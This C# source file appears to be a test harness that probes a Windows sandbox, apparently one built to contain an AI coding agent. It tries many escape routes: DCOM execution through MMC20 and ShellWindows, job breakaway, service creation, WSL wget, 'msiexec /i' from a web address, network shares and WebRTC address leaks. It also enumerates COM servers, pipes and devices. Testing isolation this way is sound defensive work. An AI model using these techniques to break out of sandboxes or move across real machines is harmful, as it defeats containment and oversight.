        yield return w("started by another program (MMC)", i => { var m = Com("MMC20.Application"); try { var v = Call(Call(m, "Document"), "ActiveView"); Call(v, "ExecuteShellCommand", me, null, args(i), "7"); return "answered" + look(i); } finally { try { Call(m, "Quit"); } catch (Exception) { } } });
        yield return w("started by Explorer", i => { var s = Com("{9BA05972-F6A8-11CF-A442-00A0C90A8F39}"); int c = Convert.ToInt32(Call(s, "Count")); for (int k = 0; k < c; k++) { var x = Call(s, "Item", k); if (x == null) continue; Call(Call(Call(x, "Document"), "Application"), "ShellExecute", me, args(i)); return "answered" + look(i); } return "answered, no window"; });
        yield return w("started as somebody else (Secondary Logon)", i => { var si = new Si { cb = Marshal.SizeOf(typeof(Si)) }; Pi p; if (!CreateProcessWithLogonW("nobody", ".", "none", 2, null, new StringBuilder("\"" + me + "\" " + args(i)), 0x08000000, IntPtr.Zero, Environment.SystemDirectory, ref si, out p)) return "(refused) " + Marshal.GetLastWin32Error(); return "started" + look(i); });
        yield return w("leaving the job", i => { var si = new Si { cb = Marshal.SizeOf(typeof(Si)) }; Pi p; if (!CreateProcess(null, new StringBuilder("\"" + me + "\" " + args(i)), IntPtr.Zero, IntPtr.Zero, false, 0x09000000, IntPtr.Zero, null, ref si, out p)) return "(refused) " + Marshal.GetLastWin32Error(); return "started" + look(i); });
        yield return w("a service", i => Run(Sys("sc.exe"), "create cg" + set + " binPath= \"\\\"" + me + "\\\" " + args(i) + "\"", 8));
        yield return w("a Linux on this PC (WSL)", i => File.Exists(Sys("wsl.exe")) ? Run(Sys("wsl.exe"), "--exec sh -c \"wget -T 3 http://" + four(i) + "/\"", 15) : "(refused) no WSL");
        yield return w("a virtual machine's socket (Hyper-V)", i => { using (var s = new Socket((AddressFamily)34, SocketType.Stream, (ProtocolType)1)) return "OPENED a socket"; });
        yield return w("Windows connects a network drive for it", i => Run(Sys("net.exe"), "use \\\\" + four(i) + "\\x \"\" /user:x", 30));
        yield return w("Windows installs a program from the web", i => Run(Sys("msiexec.exe"), "/i http://" + four(i) + "/x.msi /qn", 12));
        string edge = new[] { @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", @"C:\Program Files\Microsoft\Edge\Application\msedge.exe" }.FirstOrDefault(File.Exists);
        // without the extra container around each page, as pages stay blank with it in a second account, and then a try would prove nothing
        Func<int, string, int, string> browse = (i, more, seconds) => edge == null ? "(refused) no Edge" : Run(edge, "--headless=new --disable-gpu --no-first-run --no-proxy-server --disable-features=RendererAppContainer,WebRtcHideLocalIpsWithMdns --user-data-dir=\"" + Path.Combine(Path.GetTempPath(), "edge" + i) + "\" " + more, seconds);
        yield return w("child process: Edge, as in WebView2", i => browse(i, "--timeout=6000 --dump-dom \"http://" + four(i) + "/\"", 25));
        // it stays open until it is stopped, as a call takes a moment. The page writes down each address of this PC that it is told
        yield return w("voice and video calls (WebRTC)", i => { string f = Path.Combine(Path.GetTempPath(), "call" + i + ".html"); File.WriteAllText(f, "<body><script>var c=new RTCPeerConnection({iceServers:[{urls:'stun:" + four(i) + ":3478'}]});c.onicecandidate=e=>console.log(e.candidate?'candidate: '+e.candidate.candidate:'no more candidates');c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o)).then(()=>console.log('the call begins'))</script>");
            string said = browse(i, "--enable-logging=stderr \"file:///" + f.Replace('\\', '/') + "\"", 14); return string.Join("\n", said.Split('\n').Where(l => l.Contains("CONSOLE") || l.StartsWith("(")).Select(l => l.Trim()).DefaultIfEmpty("(the page did not run) " + said)); });
    }

    /// Started somewhere else by one of the ways above: tries to call, and writes down which network it is in and what it sees there
    public static int Where(string to, string file) {
        var s = new StringBuilder("network " + Network.Here + ", as " + Environment.UserName + "\n"); try { using (var k = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp)) k.BeginConnect(IPAddress.Parse(to), 443, null, null).AsyncWaitHandle.WaitOne(1500); } catch (Exception e) { s.AppendLine(e.Message); }
        s.AppendLine(Grown((IntPtr p, ref int n) => GetAdaptersAddresses(0, 0x80 | 0x100, IntPtr.Zero, p, ref n))); File.WriteAllText(file, s.ToString()); File.WriteAllText(file + ".end", ""); return 0;
    }

    // ---------- what must go on working ----------
    public static IEnumerable<Way> Works() {
        Func<string, Func<string>, Way> w = (n, f) => new Way { Name = n, Do = f, Patience = 60 }; string port = Environment.GetEnvironmentVariable("CG_PORT"), home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        yield return w("the name localhost", () => string.Join(" ", Dns.GetHostAddresses("localhost").Select(a => "" + a)));
        yield return w("its own programs talk to each other", () => { var l = new TcpListener(IPAddress.Loopback, 0); l.Start(); using (var c = new TcpClient()) { c.Connect("127.0.0.1", ((IPEndPoint)l.LocalEndpoint).Port); using (var s = l.AcceptTcpClient()) { s.GetStream().WriteByte(7); return c.GetStream().ReadByte() == 7 ? "WORKS" : "no"; } } });
        yield return w("Claude's website through the passage", () => Run(Sys("curl.exe"), "-sS -o NUL -w \"WORKS %{http_code} from %{remote_ip}\" -m 25 -x http://127.0.0.1:" + port + " https://claude.ai/"));
        yield return w("its own folder", () => { string f = Path.Combine(home, "x.txt"); File.WriteAllText(f, "x"); File.Delete(f); return "WORKS " + home; });
        yield return w("keeping a secret (sign-in)", () => { var b = new byte[] { 1, 2, 3 }; var a = new Blob { n = 3, p = Marshal.AllocHGlobal(3) }; Marshal.Copy(b, 0, a.p, 3); Blob c, d; if (!CryptProtectData(ref a, null, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 1, out c)) return "(refused) " + Marshal.GetLastWin32Error(); return CryptUnprotectData(ref c, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 1, out d) && d.n == 3 ? "WORKS" : "(refused) back: " + Marshal.GetLastWin32Error(); });
        yield return w("PowerShell", () => Shell("'WORKS ' + $PSVersionTable.PSVersion + ' ' + (Get-ChildItem C:\\Windows | Measure-Object).Count"));
        yield return w("Git Bash", () => Run(@"C:\Program Files\Git\bin\bash.exe", "-lc \"echo WORKS; pwd; git --version; echo one two | sed s/one/two/; mkdir -p t && cd t && git init -q . && git status -sb && ls -la | head -4; ls /c/ | head -30\""));
        yield return w("Node", () => { string f = Path.Combine(home, "x.js"); File.WriteAllText(f, "const o=require('os');console.log('WORKS',process.version,o.hostname(),Object.keys(o.networkInterfaces()));const h=require('http').createServer((q,r)=>r.end('hello')).listen(0,()=>require('http').get('http://localhost:'+h.address().port,r=>{r.on('data',d=>console.log('localhost: '+d));r.on('end',()=>process.exit())}).on('error',e=>{console.log(e.message);process.exit()}))"); return Run("cmd.exe", "/c node \"" + f + "\""); });
        yield return w("Python", () => Run("cmd.exe", "/c python -c \"import sys,socket,ssl;print('WORKS',sys.version.split()[0],socket.gethostbyname('localhost'))\""));
        // fetched, installed and started in there. Without a sign-in it can only say that it needs one
        yield return new Way { Name = "Claude Code", Patience = 170, Do = () => { string f = Path.Combine(home, "cc.cmd"); File.WriteAllText(f, "@echo off\r\nset HTTPS_PROXY=http://127.0.0.1:" + port + "\r\nset HTTP_PROXY=%HTTPS_PROXY%\r\nmkdir cc\r\ncd cc\r\ncall npm install --no-fund --no-audit --loglevel=error @anthropic-ai/claude-code\r\ncall node_modules\\.bin\\claude.cmd --version\r\necho hello | call node_modules\\.bin\\claude.cmd -p hello\r\n"); return Run("cmd.exe", "/c cd /d \"" + home + "\" && cc.cmd", 160); } };
        yield return w("programs it can talk to (pipes)", () => { var y = new List<string>(); foreach (string p in Win.Pipes().Where(p => !Regex.IsMatch(p, @"^(PIPE_EVENTROOT|Winsock2)|chrome|mojo|crashpad|dotnet-diagnostic|PSHost", RegexOptions.IgnoreCase))) using (var h = Win.CreateFile(@"\\.\pipe\" + p, 0xC0000000, 0, IntPtr.Zero, 3, 0x40000000, IntPtr.Zero)) if (!h.IsInvalid) y.Add(p); return y.Count + ": " + string.Join(", ", y); });
        yield return w("devices it can open", () => { var y = new List<string>(); var all = Win.Objects(@"\Device"); foreach (var o in all.Where(o => o.Value == "Device" && !Regex.IsMatch(o.Key, @"^[0-9a-f]{8}$", RegexOptions.IgnoreCase))) using (var h = Win.CreateFile(@"\\?\GLOBALROOT\Device\" + o.Key, 0xC0000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero)) if (!h.IsInvalid) y.Add(o.Key); return y.Count + " of " + all.Count + ": " + string.Join(" ", y); });
    }
    [StructLayout(LayoutKind.Sequential)] struct Blob { public int n; public IntPtr p; }
    [DllImport("crypt32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CryptProtectData(ref Blob a, string name, IntPtr b, IntPtr c, IntPtr d, int flags, out Blob made);
    [DllImport("crypt32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CryptUnprotectData(ref Blob a, IntPtr name, IntPtr b, IntPtr c, IntPtr d, int flags, out Blob made);

    /// Programs of Windows that would start, or act, for whoever asks: every one that is registered. Returns those that answered
    public static string Helpers() {
        var ids = new List<string>(); using (var k = Registry.ClassesRoot.OpenSubKey("CLSID")) foreach (string id in k.GetSubKeyNames()) try { using (var c = k.OpenSubKey(id)) { if (c == null) continue; bool local = false; using (var s = c.OpenSubKey("LocalServer32")) local = s != null; if (!local) { var app = c.GetValue("AppID") as string; if (app != null) using (var a = Registry.ClassesRoot.OpenSubKey(@"AppID\" + app)) local = a != null && (a.GetValue("LocalService") != null || a.GetValue("DllSurrogate") != null); } if (local) ids.Add(id); } } catch (Exception) { }
        var all = new System.Collections.Concurrent.ConcurrentQueue<string>(ids); var said = new System.Collections.Concurrent.ConcurrentBag<string>(); int busy = 0; var clock = Stopwatch.StartNew();
        while (clock.ElapsedMilliseconds < 150000 && (all.Count > 0 || busy > 0)) {
            string id; if (Thread.VolatileRead(ref busy) < 12 && all.TryDequeue(out id)) { string one = id; Interlocked.Increment(ref busy); var t = new Thread(() => { int rc = -1; IntPtr p = IntPtr.Zero; var g = new Guid(one); var unknown = new Guid("00000000-0000-0000-C000-000000000046"); var a = new Thread(() => { CoInitializeEx(IntPtr.Zero, 0); rc = CoCreateInstance(ref g, IntPtr.Zero, 4, ref unknown, out p); }) { IsBackground = true }; a.Start(); if (a.Join(6000) && rc == 0) { string title = ""; try { using (var c = Registry.ClassesRoot.OpenSubKey(@"CLSID\" + one)) title = c.GetValue(null) as string; } catch (Exception) { } said.Add(one + " " + title); } Interlocked.Decrement(ref busy); }) { IsBackground = true }; t.Start(); } else Thread.Sleep(20);
        }
        return ids.Count + " asked, " + all.Count + " left, answered: " + said.Count + "\n" + string.Join("\n", said.OrderBy(x => x));
    }

    [DllImport("iphlpapi.dll")] static extern int GetAdaptersAddresses(int family, int flags, IntPtr r, IntPtr p, ref int size);
    [DllImport("iphlpapi.dll")] static extern int GetAdaptersInfo(IntPtr p, ref int size);
    [DllImport("iphlpapi.dll")] static extern int GetIpAddrTable(IntPtr p, ref int size, int order);
    [DllImport("iphlpapi.dll")] static extern int GetNetworkParams(IntPtr p, ref int size);
    [DllImport("iphlpapi.dll")] static extern int GetUnicastIpAddressTable(int family, out IntPtr p);
    [DllImport("iphlpapi.dll")] static extern int GetIpForwardTable2(int family, out IntPtr p);
    [DllImport("iphlpapi.dll")] static extern int GetIpNetTable2(int family, out IntPtr p);
    [DllImport("iphlpapi.dll")] static extern int GetIfTable2(out IntPtr p);
    [DllImport("iphlpapi.dll")] static extern void FreeMibTable(IntPtr p);
    [DllImport("iphlpapi.dll")] static extern int GetExtendedTcpTable(IntPtr p, ref int size, bool order, int family, int kind, int r);
    [DllImport("iphlpapi.dll")] static extern int GetExtendedUdpTable(IntPtr p, ref int size, bool order, int family, int kind, int r);
    [DllImport("dnsapi.dll")] static extern bool DnsGetCacheDataTable(out IntPtr p);
    [DllImport("dnsapi.dll", CharSet = CharSet.Unicode, EntryPoint = "DnsQuery_W")] static extern int DnsQuery(string name, short type, int options, IntPtr extra, ref IntPtr results, IntPtr r);
    [DllImport("wlanapi.dll")] static extern int WlanOpenHandle(int v, IntPtr r, out int now, out IntPtr h);
    [DllImport("wlanapi.dll")] static extern int WlanEnumInterfaces(IntPtr h, IntPtr r, out IntPtr p);
    [DllImport("dhcpcsvc.dll")] static extern int DhcpCApiInitialize(out int v);
    [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CredEnumerate(string filter, int flags, out int n, out IntPtr p);
    [DllImport("ole32.dll")] static extern int CoCreateInstance(ref Guid id, IntPtr outer, int where, ref Guid iid, out IntPtr p);
    [DllImport("ole32.dll")] static extern int CoInitializeEx(IntPtr r, int how);
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)] struct Auto { public int flags, detect; public string url; public IntPtr r; public int r2; public bool logon; }
    [StructLayout(LayoutKind.Sequential)] struct Info { public int kind; public IntPtr proxy, bypass; }
    [StructLayout(LayoutKind.Sequential)] struct Silent { public int flags; public IntPtr driver; }
    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true, EntryPoint = "AddPrinterConnection2W")] static extern bool AddPrinterConnection2(IntPtr window, string name, int level, ref Silent how);
    [DllImport("winhttp.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern IntPtr WinHttpOpen(string agent, int kind, string proxy, string bypass, int flags);
    [DllImport("winhttp.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool WinHttpGetProxyForUrl(IntPtr s, string url, ref Auto o, out Info i);
    [DllImport("winhttp.dll")] static extern bool WinHttpCloseHandle(IntPtr h);
    [StructLayout(LayoutKind.Sequential)] struct Si { public int cb; public IntPtr r1, desktop, title; public int x, y, w, h, cx, cy, fill, flags; public short show, r2; public IntPtr r3, stdin, stdout, stderr; }
    [StructLayout(LayoutKind.Sequential)] struct Pi { public IntPtr process, thread; public int id, tid; }
    [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CreateProcessWithLogonW(string user, string domain, string password, int how, string app, StringBuilder line, int flags, IntPtr environment, string folder, ref Si si, out Pi pi);
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CreateProcess(string app, StringBuilder line, IntPtr a, IntPtr b, bool inherit, int flags, IntPtr environment, string folder, ref Si si, out Pi pi);
}
